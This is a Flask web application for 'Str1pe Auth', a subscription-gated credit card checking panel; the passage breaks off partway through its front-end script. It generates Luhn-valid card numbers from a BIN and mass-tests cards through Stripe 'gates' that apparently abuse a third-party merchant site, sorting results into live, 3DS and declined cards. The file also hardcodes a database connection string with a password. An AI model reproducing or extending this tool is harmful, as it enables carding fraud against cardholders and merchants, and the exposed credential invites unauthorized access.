from flask import Flask, render_template_string, request, jsonify, session, redirect, url_for, send_from_directory
import requests
import re
import random
import string
import time
import hashlib
import os
import json
from functools import wraps
from concurrent.futures import ThreadPoolExecutor
from contextlib import contextmanager

app = Flask(__name__)
app.secret_key = os.environ.get('FLASK_SECRET_KEY', 'str1pe-auth-secret-key-2024-stable')

SITE_URL = 'https://icc-sd.org'

ua_list = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15',
]

import psycopg2

DB_URL = "postgresql://neondb_owner:npg_nBOX7auiD2em@ep-lucky-moon-a1zee104-pooler.ap-southeast-1.aws.neon.tech/neondb?sslmode=require"

def get_fresh_connection():
    if not DB_URL:
        return None
    try:
        conn = psycopg2.connect(DB_URL, connect_timeout=10)
        conn.autocommit = False
        return conn
    except Exception as e:
        print(f"DB connection error: {e}")
        return None

@contextmanager
def get_db_conn():
    conn = None
    try:
        conn = get_fresh_connection()
        if conn is None:
            raise Exception("Could not connect to database")
        yield conn
    except Exception:
        if conn:
            try:
                conn.rollback()
            except:
                pass
        raise
    finally:
        if conn:
            try:
                conn.close()
            except:
                pass

def init_tables():
    try:
        with get_db_conn() as conn:
            cur = conn.cursor()
            cur.execute("""
                CREATE TABLE IF NOT EXISTS activation_keys (
                    id SERIAL PRIMARY KEY,
                    key_code TEXT UNIQUE NOT NULL,
                    duration_seconds BIGINT NOT NULL,
                    created_at BIGINT NOT NULL,
                    used_by TEXT,
                    used_at BIGINT,
                    is_used BOOLEAN DEFAULT FALSE
                )
            """)
            cur.execute("""
                CREATE TABLE IF NOT EXISTS accounts (
                    id SERIAL PRIMARY KEY,
                    username TEXT UNIQUE NOT NULL,
                    password_hash TEXT NOT NULL,
                    duration_seconds BIGINT NOT NULL,
                    created_at BIGINT NOT NULL,
                    first_login_at BIGINT,
                    expires_at BIGINT,
                    device_fingerprint TEXT,
                    is_active BOOLEAN DEFAULT TRUE
                )
            """)
            cur.execute("""
                CREATE TABLE IF NOT EXISTS account_sessions (
                    session_id TEXT PRIMARY KEY,
                    account_id INTEGER REFERENCES accounts(id),
                    fingerprint TEXT,
                    ip_address TEXT,
                    user_agent TEXT,
                    created_at BIGINT NOT NULL,
                    last_seen BIGINT NOT NULL,
                    is_active BOOLEAN DEFAULT TRUE
                )
            """)
            conn.commit()
            cur.close()
    except Exception as e:
        print(f"DB init error: {e}")

init_tables()

def hash_password(password, salt=None):
    if not salt:
        salt = os.urandom(16).hex()
    hashed = hashlib.pbkdf2_hmac('sha256', password.encode(), salt.encode(), 100000).hex()
    return f"{salt}:{hashed}"

def verify_password(password, stored_hash):
    try:
        if ':' in stored_hash:
            salt, hashed = stored_hash.split(':')
        elif '$' in stored_hash:
            salt, hashed = stored_hash.split('$')
        else:
            return False
        check = hashlib.pbkdf2_hmac('sha256', password.encode(), salt.encode(), 100000).hex()
        return check == hashed
    except Exception as e:
        print(f"Password verify error: {e}")
        return False

def check_session():
    if 'session_id' not in session:
        return False
    try:
        with get_db_conn() as conn:
            cur = conn.cursor()
            cur.execute("""
                SELECT s.is_active, a.expires_at, a.is_active as acc_active, a.device_fingerprint, s.fingerprint
                FROM account_sessions s
                JOIN accounts a ON s.account_id = a.id
                WHERE s.session_id = %s
            """, (session['session_id'],))
            row = cur.fetchone()
            cur.close()
            
            if not row:
                return False
            
            sess_active, expires_at, acc_active, stored_fp, sess_fp = row
            now = int(time.time())
            
            if not sess_active or not acc_active:
                session.clear()
                return False
            
            if expires_at and now > expires_at:
                session.clear()
                return False
            
            return True
    except:
        return False

def login_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if not check_session():
            return redirect(url_for('login'))
        return f(*args, **kwargs)
    return decorated

AUTH_STYLES = '''
    * { margin: 0; padding: 0; box-sizing: border-box; }
    body {
        font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
        background: #0a0a0a;
        color: #fff;
        min-height: 100vh;
        display: flex;
        align-items: center;
        justify-content: center;
    }
    .auth-box {
        background: #111;
        border: 1px solid #222;
        border-radius: 15px;
        padding: 40px;
        width: 100%;
        max-width: 400px;
        text-align: center;
    }
    h1 {
        font-size: 2rem;
        background: linear-gradient(135deg, #667eea, #764ba2);
        -webkit-background-clip: text;
        -webkit-text-fill-color: transparent;
        background-clip: text;
        margin-bottom: 10px;
    }
    .subtitle { color: #666; margin-bottom: 30px; font-size: 0.9rem; }
    .input-group { margin-bottom: 20px; text-align: left; }
    .input-group label { display: block; color: #888; font-size: 0.85rem; margin-bottom: 8px; }
    input {
        width: 100%;
        padding: 14px 16px;
        background: #0a0a0a;
        border: 1px solid #333;
        border-radius: 8px;
        color: #fff;
        font-size: 1rem;
    }
    input:focus { outline: none; border-color: #667eea; }
    .btn {
        width: 100%;
        padding: 14px;
        background: linear-gradient(135deg, #667eea, #764ba2);
        border: none;
        border-radius: 8px;
        color: #fff;
        font-size: 1rem;
        font-weight: 600;
        cursor: pointer;
        transition: all 0.3s ease;
    }
    .btn:hover { transform: translateY(-2px); box-shadow: 0 5px 20px rgba(102, 126, 234, 0.3); }
    .error { color: #ef4444; margin-top: 15px; font-size: 0.9rem; }
    .success { color: #10b981; margin-top: 15px; font-size: 0.9rem; }
    .contact { margin-top: 25px; color: #666; font-size: 0.8rem; }
    .contact a { color: #667eea; text-decoration: none; }
    .lock-info { background: #1a1a1a; border: 1px solid #333; border-radius: 8px; padding: 12px; margin-top: 20px; font-size: 0.75rem; color: #888; }
    .lock-info span { color: #10b981; }
    .switch-link { margin-top: 20px; font-size: 0.9rem; color: #888; }
    .switch-link a { color: #667eea; text-decoration: none; font-weight: 600; }
'''

FINGERPRINT_SCRIPT = '''
    function getFingerprint() {
        const canvas = document.createElement('canvas');
        const ctx = canvas.getContext('2d');
        ctx.textBaseline = 'top';
        ctx.font = '14px Arial';
        ctx.fillText('Str1pe Auth Fingerprint', 2, 2);
        const canvasData = canvas.toDataURL();
        
        const screenData = [
            screen.width, screen.height, screen.colorDepth,
            navigator.language, navigator.platform,
            navigator.hardwareConcurrency || 0,
            new Date().getTimezoneOffset(),
            navigator.userAgent
        ].join('|');
        
        const combined = canvasData + screenData;
        let hash = 0;
        for (let i = 0; i < combined.length; i++) {
            const char = combined.charCodeAt(i);
            hash = ((hash << 5) - hash) + char;
            hash = hash & hash;
        }
        return Math.abs(hash).toString(16);
    }
    
    document.getElementById('fingerprint').value = getFingerprint();
'''

LOGIN_PAGE = '''
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Str1pe Auth - Login</title>
    <style>''' + AUTH_STYLES + '''</style>
</head>
<body>
    <div class="auth-box">
        <h1>Str1pe Auth</h1>
        <p class="subtitle">Enter your credentials to continue</p>
        <form method="POST" id="login-form">
            <input type="hidden" name="fingerprint" id="fingerprint">
            <div class="input-group">
                <label>Username</label>
                <input type="text" name="username" placeholder="Enter username" required autocomplete="off">
            </div>
            <div class="input-group">
                <label>Password</label>
                <input type="password" name="password" placeholder="Enter password" required autocomplete="off">
            </div>
            <button type="submit" class="btn">Login</button>
        </form>
        {% if error %}
        <p class="error">{{ error }}</p>
        {% endif %}
        <p class="switch-link">Have a key? <a href="/register">Register here</a></p>
        <p class="contact">Need access? <a href="https://t.me/shogunro1">Contact @shogunro1</a></p>
    </div>
    <script>''' + FINGERPRINT_SCRIPT + '''</script>
</body>
</html>
'''

REGISTER_PAGE = '''
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Str1pe Auth - Register</title>
    <style>''' + AUTH_STYLES + '''</style>
</head>
<body>
    <div class="auth-box">
        <h1>Str1pe Auth</h1>
        <p class="subtitle">Register with your activation key</p>
        <form method="POST" id="register-form">
            <input type="hidden" name="fingerprint" id="fingerprint">
            <div class="input-group">
                <label>Username</label>
                <input type="text" name="username" placeholder="Choose a username" required autocomplete="off">
            </div>
            <div class="input-group">
                <label>Password</label>
                <input type="password" name="password" placeholder="Choose a password" required autocomplete="off">
            </div>
            <div class="input-group">
                <label>Activation Key</label>
                <input type="text" name="key" placeholder="Enter your activation key" required autocomplete="off">
            </div>
            <button type="submit" class="btn">Register</button>
        </form>
        {% if error %}
        <p class="error">{{ error }}</p>
        {% endif %}
        {% if success %}
        <p class="success">{{ success }}</p>
        {% endif %}
        <p class="switch-link">Already registered? <a href="/login">Login here</a></p>
        <p class="contact">Need a key? <a href="https://t.me/shogunro1">Contact @shogunro1</a></p>
    </div>
    <script>''' + FINGERPRINT_SCRIPT + '''</script>
</body>
</html>
'''

HTML_TEMPLATE = '''
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Str1pe Auth</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            background: #0a0a0a;
            color: #fff;
            min-height: 100vh;
            padding: 15px;
        }
        .container { max-width: 1100px; margin: 0 auto; }
        .header { text-align: center; padding: 20px 0; border-bottom: 1px solid #222; margin-bottom: 20px; display: flex; justify-content: space-between; align-items: center; }
        .header-left { text-align: left; }
        .header h1 {
            font-size: 1.8rem;
            background: linear-gradient(135deg, #667eea, #764ba2);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            background-clip: text;
        }
        .header p { color: #666; margin-top: 5px; font-size: 0.85rem; }
        .header p a { color: #667eea; text-decoration: none; }
        .session-info { text-align: right; font-size: 0.8rem; color: #666; }
        .session-info .time { color: #10b981; font-weight: 600; }
        .session-info .user { color: #667eea; font-weight: 600; }
        .logout-btn { background: #222; border: 1px solid #333; padding: 8px 16px; border-radius: 6px; color: #888; cursor: pointer; font-size: 0.8rem; margin-top: 8px; }
        .logout-btn:hover { background: #ef4444; color: #fff; border-color: #ef4444; }
        .card { background: #111; border: 1px solid #222; border-radius: 10px; padding: 15px; margin-bottom: 12px; }
        .card-title {
            font-size: 0.9rem;
            color: #888;
            margin-bottom: 12px;
            display: flex;
            align-items: center;
            gap: 8px;
            font-weight: 600;
        }
        .card-title::before {
            content: '';
            width: 3px;
            height: 16px;
            background: linear-gradient(135deg, #667eea, #764ba2);
            border-radius: 2px;
        }
        .gen-container {
            display: grid;
            grid-template-columns: 2fr 1fr 1fr 1fr 1fr auto;
            gap: 8px;
            align-items: end;
            margin-bottom: 12px;
        }
        @media (max-width: 900px) { .gen-container { grid-template-columns: 1fr; } }
        .input-group { margin-bottom: 0; }
        .input-group label { display: block; color: #666; font-size: 0.75rem; margin-bottom: 4px; }
        input, select, textarea {
            width: 100%;
            padding: 10px 12px;
            background: #0a0a0a;
            border: 1px solid #333;
            border-radius: 6px;
            color: #fff;
            font-size: 0.9rem;
            transition: all 0.3s ease;
        }
        textarea { resize: vertical; min-height: 80px; font-family: 'Courier New', monospace; }
        input:focus, select:focus, textarea:focus {
            outline: none;
            border-color: #667eea;
            box-shadow: 0 0 0 3px rgba(102, 126, 234, 0.1);
        }
        .btn {
            width: 100%;
            padding: 10px;
            border: none;
            border-radius: 6px;
            font-size: 0.85rem;
            font-weight: 600;
            cursor: pointer;
            transition: all 0.3s cubic-bezier(0.4, 0, 0.2, 1);
            white-space: nowrap;
            position: relative;
            overflow: hidden;
        }
        .btn::before {
            content: '';
            position: absolute;
            top: 50%;
            left: 50%;
            width: 0;
            height: 0;
            border-radius: 50%;
            background: rgba(255, 255, 255, 0.3);
            transform: translate(-50%, -50%);
            transition: width 0.6s ease, height 0.6s ease;
        }
        .btn:active::before {
            width: 300px;
            height: 300px;
        }
        .btn-primary { background: linear-gradient(135deg, #667eea, #764ba2); color: #fff; }
        .btn-primary:hover { transform: translateY(-2px) scale(1.02); box-shadow: 0 8px 25px rgba(102, 126, 234, 0.4); }
        .btn-primary:active { transform: translateY(0) scale(0.98); }
        .btn-secondary { background: #1a1a1a; color: #888; border: 1px solid #333; }
        .btn-secondary:hover { background: #222; color: #fff; transform: translateY(-1px); box-shadow: 0 4px 12px rgba(0, 0, 0, 0.3); }
        .btn-secondary:active { transform: translateY(0) scale(0.98); }
        .btn-small { padding: 6px 8px; font-size: 0.75rem; }
        .btn:disabled { opacity: 0.5; cursor: not-allowed; transform: none !important; }
        
        .toast-container {
            position: fixed;
            top: 20px;
            right: 20px;
            z-index: 9999;
            display: flex;
            flex-direction: column;
            gap: 10px;
            pointer-events: none;
        }
        .toast {
            background: linear-gradient(135deg, #1a1a1a, #222);
            border: 1px solid #333;
            border-radius: 12px;
            padding: 16px 20px;
            min-width: 280px;
            box-shadow: 0 10px 40px rgba(0, 0, 0, 0.5);
            animation: slideIn 0.4s cubic-bezier(0.4, 0, 0.2, 1), fadeOut 0.4s ease 2.6s forwards;
            pointer-events: auto;
        }
        .toast-title {
            font-weight: 700;
            font-size: 0.95rem;
            margin-bottom: 4px;
            display: flex;
            align-items: center;
            gap: 8px;
        }
        .toast-msg {
            color: #888;
            font-size: 0.85rem;
        }
        .toast.success { border-left: 4px solid #10b981; }
        .toast.success .toast-title { color: #10b981; }
        .toast.info { border-left: 4px solid #667eea; }
        .toast.info .toast-title { color: #667eea; }
        .toast.warning { border-left: 4px solid #f59e0b; }
        .toast.warning .toast-title { color: #f59e0b; }
        .toast.error { border-left: 4px solid #ef4444; }
        .toast.error .toast-title { color: #ef4444; }
        @keyframes slideIn {
            from { transform: translateX(100%); opacity: 0; }
            to { transform: translateX(0); opacity: 1; }
        }
        @keyframes fadeOut {
            from { opacity: 1; transform: translateX(0); }
            to { opacity: 0; transform: translateX(100%); }
        }
        .stats { display: grid; grid-template-columns: repeat(5, 1fr); gap: 8px; margin-bottom: 15px; }
        .stat-item { background: #111; border: 1px solid #222; border-radius: 8px; padding: 12px; text-align: center; }
        .stat-value { font-size: 1.3rem; font-weight: 700; }
        .stat-label { font-size: 0.7rem; color: #666; margin-top: 3px; }
        .stat-cvv .stat-value { color: #10b981; }
        .stat-ccn .stat-value { color: #3b82f6; }
        .stat-3ds .stat-value { color: #f59e0b; }
        .stat-die .stat-value { color: #ef4444; }
        .stat-err .stat-value { color: #8b5cf6; }
        .tabs { display: flex; gap: 8px; margin-bottom: 12px; }
        .tab { flex: 1; padding: 10px; background: #1a1a1a; border: 1px solid #333; border-radius: 8px; text-align: center; cursor: pointer; transition: all 0.3s ease; font-weight: 500; color: #888; font-size: 0.85rem; }
        .tab:hover { background: #222; color: #fff; }
        .tab.active { background: linear-gradient(135deg, #667eea, #764ba2); color: #fff; border-color: transparent; }
        .tab-content { display: none; }
        .tab-content.active { display: block; }
        .mass-controls { display: grid; grid-template-columns: 1fr 1fr 1fr; gap: 8px; margin-bottom: 12px; }
        .progress-bar { width: 100%; height: 6px; background: #222; border-radius: 3px; margin-bottom: 8px; overflow: hidden; display: none; }
        .progress-fill { height: 100%; background: linear-gradient(90deg, #10b981, #667eea); transition: width 0.3s ease; }
        .results-container { display: flex; flex-direction: column; gap: 12px; margin-top: 12px; }
        .result-section {
            background: #1a1a1a;
            border: 1px solid #333;
            border-radius: 8px;
            padding: 12px;
            border-left: 4px solid #666;
        }
        .result-section.cvv { border-left-color: #10b981; }
        .result-section.ccn { border-left-color: #3b82f6; }
        .result-section.otp { border-left-color: #f59e0b; }
        .result-section.declined { border-left-color: #ef4444; }
        .result-section.error { border-left-color: #8b5cf6; }
        .result-header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 10px;
            padding-bottom: 10px;
            border-bottom: 1px solid #222;
        }
        .result-title {
            font-weight: 600;
            font-size: 0.9rem;
            display: flex;
            align-items: center;
            gap: 8px;
        }
        .result-count {
            background: #222;
            padding: 2px 8px;
            border-radius: 12px;
            font-size: 0.75rem;
            font-weight: 600;
        }
        .result-actions { display: flex; gap: 6px; }
        .result-items {
            max-height: 0;
            overflow: hidden;
            transition: max-height 0.3s ease;
        }
        .result-items.show { max-height: 300px; overflow-y: auto; }
        .result-card {
            background: #222;
            border-radius: 6px;
            padding: 8px 10px;
            margin-bottom: 6px;
            font-family: 'Courier New', monospace;
            font-size: 0.8rem;
            word-break: break-all;
        }
        .result-card .cc { color: #fff; }
        .result-card .msg { color: #888; font-size: 0.75rem; margin-top: 4px; }
    </style>
</head>
<body>
    <div class="toast-container" id="toast-container"></div>
    <div class="container">
        <div class="header">
            <div class="header-left">
                <h1>Str1pe Auth</h1>
                <p>Contact: <a href="https://t.me/shogunro1">@shogunro1</a> | Feedback: <a href="https://t.me/pidbaks2">@pidbaks2</a></p>
            </div>
            <div class="session-info">
                <div>User: <span class="user">{{ username }}</span></div>
                <div>Expires: <span class="time" id="timer">--:--:--</span></div>
                <button class="logout-btn" onclick="logout()">Logout</button>
            </div>
        </div>

        <div class="card">
            <div class="card-title">CC Generator</div>
            <div class="gen-container">
                <div class="input-group">
                    <label>BIN (6-16 digits)</label>
                    <input type="text" id="bin-input" placeholder="Enter BIN" maxlength="16">
                </div>
                <div class="input-group">
                    <label>Month</label>
                    <select id="month-select">
                        <option value="rnd">Random</option>
                        <option value="01">01</option><option value="02">02</option><option value="03">03</option>
                        <option value="04">04</option><option value="05">05</option><option value="06">06</option>
                        <option value="07">07</option><option value="08">08</option><option value="09">09</option>
                        <option value="10">10</option><option value="11">11</option><option value="12">12</option>
                    </select>
                </div>
                <div class="input-group">
                    <label>Year</label>
                    <select id="year-select">
                        <option value="rnd">Random</option>
                        <option value="25">2025</option><option value="26">2026</option><option value="27">2027</option>
                        <option value="28">2028</option><option value="29">2029</option><option value="30">2030</option>
                    </select>
                </div>
                <div class="input-group">
                    <label>CVV (blank=random)</label>
                    <input type="text" id="cvv-input" placeholder="Random" maxlength="4">
                </div>
                <div class="input-group">
                    <label>Amount (1-1000)</label>
                    <input type="number" id="amount-input" value="10" min="1" max="1000">
                </div>
                <button class="btn btn-primary" onclick="generateCards()">Generate</button>
            </div>
        </div>

        <div class="card">
            <div class="card-title">CC Checker</div>
            <div style="margin-bottom: 12px;">
                <label style="color: #888; font-size: 0.8rem; margin-bottom: 4px; display: block;">Gate</label>
                <select id="gate-select" style="width: 100%; padding: 10px; background: #1a1a1a; border: 1px solid #333; border-radius: 6px; color: #fff; font-size: 0.9rem;">
                    <option value="icc">Stripe Auth CVV/CCN</option>
                    <option value="gloogs">Stripe CVV</option>
                    <option value="galaxy">Stripe Auth 3</option>
                    <option value="charge1">1$ Charge Str</option>
                </select>
            </div>
            <div class="tabs">
                <div class="tab active" onclick="switchTab('single')">Single Check</div>
                <div class="tab" onclick="switchTab('mass')">Mass Check</div>
            </div>
            
            <div id="single-tab" class="tab-content active">
                <div style="display: flex; gap: 8px;">
                    <input type="text" id="cc-input" placeholder="4111111111111111|12|25|123" style="flex: 1;">
                    <button class="btn btn-primary" onclick="checkCard()" style="width: auto; padding: 10px 20px;">Check</button>
                </div>
            </div>
            
            <div id="mass-tab" class="tab-content">
                <textarea id="mass-input" placeholder="Enter cards (one per line)&#10;Format: CC|MM|YY|CVV"></textarea>
                <div class="mass-controls">
                    <button class="btn btn-primary" onclick="startMassCheck()" id="mass-btn">Start Mass Check</button>
                    <button class="btn btn-secondary" onclick="stopMassCheck()">Stop</button>
                    <button class="btn btn-secondary" onclick="clearMassInput()">Clear Input</button>
                </div>
                <div class="progress-bar" id="progress-bar">
                    <div class="progress-fill" id="progress-fill"></div>
                </div>
            </div>
        </div>

        <div class="stats">
            <div class="stat-item stat-cvv"><div class="stat-value" id="stat-cvv">0</div><div class="stat-label">CVV LIVE</div></div>
            <div class="stat-item stat-ccn"><div class="stat-value" id="stat-ccn">0</div><div class="stat-label">CCN LIVE</div></div>
            <div class="stat-item stat-3ds"><div class="stat-value" id="stat-3ds">0</div><div class="stat-label">3DS OTP</div></div>
            <div class="stat-item stat-die"><div class="stat-value" id="stat-die">0</div><div class="stat-label">DECLINED</div></div>
            <div class="stat-item stat-err"><div class="stat-value" id="stat-err">0</div><div class="stat-label">ERROR</div></div>
        </div>

        <div class="results-container">
            <div class="result-section cvv">
                <div class="result-header">
                    <div class="result-title">CVV LIVE <span class="result-count" id="cvv-count">0</span></div>
                    <div class="result-actions">
                        <button class="btn btn-secondary btn-small" onclick="toggleResults('cvv-items')">Toggle</button>
                        <button class="btn btn-secondary btn-small" onclick="copyResults('cvv-items')">Copy</button>
                        <button class="btn btn-secondary btn-small" onclick="clearResults('cvv-items', 'cvv-count')">Clear</button>
                    </div>
                </div>
                <div class="result-items" id="cvv-items"></div>
            </div>
            <div class="result-section ccn">
                <div class="result-header">
                    <div class="result-title">CCN LIVE <span class="result-count" id="ccn-count">0</span></div>
                    <div class="result-actions">
                        <button class="btn btn-secondary btn-small" onclick="toggleResults('ccn-items')">Toggle</button>
                        <button class="btn btn-secondary btn-small" onclick="copyResults('ccn-items')">Copy</button>
                        <button class="btn btn-secondary btn-small" onclick="clearResults('ccn-items', 'ccn-count')">Clear</button>
                    </div>
                </div>
                <div class="result-items" id="ccn-items"></div>
            </div>
            <div class="result-section otp">
                <div class="result-header">
                    <div class="result-title">3DS OTP <span class="result-count" id="otp-count">0</span></div>
                    <div class="result-actions">
                        <button class="btn btn-secondary btn-small" onclick="toggleResults('otp-items')">Toggle</button>
                        <button class="btn btn-secondary btn-small" onclick="copyResults('otp-items')">Copy</button>
                        <button class="btn btn-secondary btn-small" onclick="clearResults('otp-items', 'otp-count')">Clear</button>
                    </div>
                </div>
                <div class="result-items" id="otp-items"></div>
            </div>
            <div class="result-section declined">
                <div class="result-header">
                    <div class="result-title">DECLINED <span class="result-count" id="die-count">0</span></div>
                    <div class="result-actions">
                        <button class="btn btn-secondary btn-small" onclick="toggleResults('die-items')">Toggle</button>
                        <button class="btn btn-secondary btn-small" onclick="copyResults('die-items')">Copy</button>
                        <button class="btn btn-secondary btn-small" onclick="clearResults('die-items', 'die-count')">Clear</button>
                    </div>
                </div>
                <div class="result-items" id="die-items"></div>
            </div>
            <div class="result-section error">
                <div class="result-header">
                    <div class="result-title">ERROR <span class="result-count" id="err-count">0</span></div>
                    <div class="result-actions">
                        <button class="btn btn-secondary btn-small" onclick="toggleResults('err-items')">Toggle</button>
                        <button class="btn btn-secondary btn-small" onclick="copyResults('err-items')">Copy</button>
                        <button class="btn btn-secondary btn-small" onclick="clearResults('err-items', 'err-count')">Clear</button>
                    </div>
                </div>
                <div class="result-items" id="err-items"></div>
            </div>
        </div>
        
        <div style="text-align: center; margin-top: 20px; color: #444; font-size: 0.75rem;">
            <button class="btn btn-secondary" onclick="clearAllResults()" style="width: auto; padding: 8px 16px;">Clear All Results</button>
        </div>
    </div>

    <script>
        const sessionExpiry = {{ session_expiry }};
        let stats = { cvv: 0, ccn: 0, otp: 0, die: 0, err: 0 };
        let massRunning = false;
        
        function showToast(title, message, type = 'info') {
            const container = document.getElementById('toast-container');
            const toast = document.createElement('div');
            toast.className = `toast ${type}`;
            toast.innerHTML = `<div class="toast-title">${title}</div><div class="toast-msg">${message}</div>`;
            container.appendChild(toast);
            setTimeout(() => toast.remove(), 3000);
        }
        
        function updateSessionTimer() {
            const timerEl = document.getElementById('timer');
            if (!timerEl) return;
            
            const now = Math.floor(Date.now() / 1000);
            const remaining = sessionExpiry - now;
            
            if (remaining <= 0) {
                timerEl.textContent = 'EXPIRED';
                timerEl.style.color = '#ef4444';
                setTimeout(() => window.location.href = '/logout', 2000);
                return;
            }
            
            const h = Math.floor(remaining / 3600);
            const m = Math.floor((remaining % 3600) / 60);
            const s = remaining % 60;
            timerEl.textContent = `${h.toString().padStart(2, '0')}:${m.toString().padStart(2, '0')}:${s.toString().padStart(2, '0')}`;
        }
        
        if (sessionExpiry > 0) {
            updateSessionTimer();
            setInterval(updateSessionTimer, 1000);
        }
        
        function logout() { window.location.href = '/logout'; }
        
        function luhn(num) {
            let sum = 0;
            let alt = false;
            for (let i = num.length - 1; i >= 0; i--) {
                let n = parseInt(num[i], 10);
                if (alt) {
                    n *= 2;
                    if (n > 9) n -= 9;
                }
                sum += n;
                alt = !alt;
            }
            return sum % 10 === 0;
        }
        
        function genLuhn(partial) {
            for (let i = 0; i <= 9; i++) {
                if (luhn(partial + i)) return partial + i;
            }
            return partial + '0';
        }
        
        function generateCards() {
            const bin = document.getElementById('bin-input').value.replace(/\\D/g, '');
            const month = document.getElementById('month-select').value;
            const year = document.getElementById('year-select').value;
            const customCvv = document.getElementById('cvv-input').value.replace(/\\D/g, '');
            const amount = Math.min(1000, Math.max(1, parseInt(document.getElementById('amount-input').value) || 10));
            
            if (bin.length < 6 || bin.length > 16) {
                showToast('Error', 'BIN must be 6-16 digits', 'error');
                return;
            }
            
            const cards = [];
            for (let i = 0; i < amount; i++) {
                let cc = bin;
                while (cc.length < 15) cc += Math.floor(Math.random() * 10);
                cc = genLuhn(cc);
                
                const mm = month === 'rnd' ? String(Math.floor(Math.random() * 12) + 1).padStart(2, '0') : month;
                const yy = year === 'rnd' ? String(25 + Math.floor(Math.random() * 6)) : year;
                const cvv = customCvv.length >= 3 ? customCvv : String(Math.floor(Math.random() * 900) + 100);
                
                cards.push(`${cc}|${mm}|${yy}|${cvv}`);
            }
            
            const cardsText = cards.join('\\n');
            document.getElementById('mass-input').value = cardsText;
            
            showToast('Cards Generated', `Amount: ${amount} cards`, 'success');
        }
        
        function switchTab(tab) {
            document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
            document.querySelectorAll('.tab-content').forEach(t => t.classList.remove('active'));
            event.target.classList.add('active');
            document.getElementById(tab + '-tab').classList.add('active');
        }
        
        function updateStats() {
            document.getElementById('stat-cvv').textContent = stats.cvv;
            document.getElementById('stat-ccn').textContent = stats.ccn;
            document.getElementById('stat-3ds').textContent = stats.otp;
            document.getElementById('stat-die').textContent = stats.die;
            document.getElementById('stat-err').textContent = stats.err;
        }
        
        function addResult(status, card, message, binInfo) {
            const mapping = { 'CVV_LIVE': 'cvv', 'CCN_LIVE': 'ccn', '3DS': 'otp', 'DECLINED': 'die', 'ERROR': 'err', 'STRIPE_ERROR': 'err' };
            const type = mapping[status] || 'err';
            stats[type]++;
            updateStats();
            
            const container = document.getElementById(type + '-items');
            const count = document.getElementById(type + '-count');
            count.textContent = parseInt(count.textContent) + 1;
            
            const div = document.createElement('div');
            div.className = 'result-card';
            const binText = binInfo ? ` | ${binInfo.brand || ''} ${binInfo.type || ''} ${binInfo.country || ''}` : '';
            div.innerHTML = `<div class="cc">${card}${binText}</div><div class="msg">${message}</div>`;
            container.insertBefore(div, container.firstChild);
            container.classList.add('show');
        }
        
        async function checkCard(card, silent = false) {
            const input = card || document.getElementById('cc-input').value.trim();
            if (!input) return;
            
            const gate = document.getElementById('gate-select').value;
            
            if (!silent && !card) {
                showToast('Single Check', `Checking card...`, 'info');
            }
            
            try {
                const res = await fetch('/check', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ card: input, gate: gate })
                });
                const data = await res.json();
                addResult(data.status, input, data.message, data.bin_info);
            } catch (e) {
                addResult('ERROR', input, 'Request failed: ' + e.message, null);
            }
        }
        
        async function startMassCheck() {
            const input = document.getElementById('mass-input').value.trim();
            if (!input) {
                showToast('Error', 'No cards to check', 'error');
                return;
            }
            
            const cards = input.split('\\n').map(c => c.trim()).filter(c => c && c.includes('|'));
            if (cards.length === 0) {
                showToast('Error', 'No valid cards found', 'error');
                return;
            }
            
            showToast('Started Mass Checking', `Loaded cards: ${cards.length}`, 'info');
            
            massRunning = true;
            document.getElementById('mass-btn').disabled = true;
            document.getElementById('progress-bar').style.display = 'block';
            
            let completed = 0;
            const workers = 5;
            let index = 0;
            
            async function worker() {
                while (massRunning && index < cards.length) {
                    const card = cards[index++];
                    await checkCard(card, true);
                    completed++;
                    document.getElementById('progress-fill').style.width = (completed / cards.length * 100) + '%';
                }
            }
            
            await Promise.all(Array(workers).fill().map(() => worker()));
            
            massRunning = false;
            document.getElementById('mass-btn').disabled = false;
            showToast('Mass Check Complete', `Checked: ${completed} cards`, 'success');
        }
        
        function stopMassCheck() {
            massRunning = false;
            document.getElementById('mass-btn').disabled = false;
            showToast('Stopped', 'Mass check stopped', 'warning');
        }
        
        function clearMassInput() {
            document.getElementById('mass-input').value = '';
            document.getElementById('progress-bar').style.display = 'none';
            document.getElementById('progress-fill').style.width = '0%';
            showToast('Cleared', 'Input cleared', 'info');
        }
        
        function copyResults(id) {
            const container = document.getElementById(id);
            const items = container.querySelectorAll('.result-card');
            let text = '';
            items.forEach(item => {
                text += item.textContent + '\\n';
            });
            navigator.clipboard.writeText(text);
            showToast('Copied', `${items.length} cards copied to clipboard`, 'success');
        }
        
        function toggleResults(id) {
            const container = document.getElementById(id);
            container.classList.toggle('show');
        }
        
        function clearResults(id, countId) {
            document.getElementById(id).innerHTML = '';
            document.getElementById(countId).textContent = '0';
            document.getElementById(id).classList.remove('show');
        }
        
        function clearAllResults() {
            clearResults('cvv-items', 'cvv-count');
            clearResults('ccn-items', 'ccn-count');
            clearResults('otp-items', 'otp-count');
            clearResults('die-items', 'die-count');
            clearResults('err-items', 'err-count');
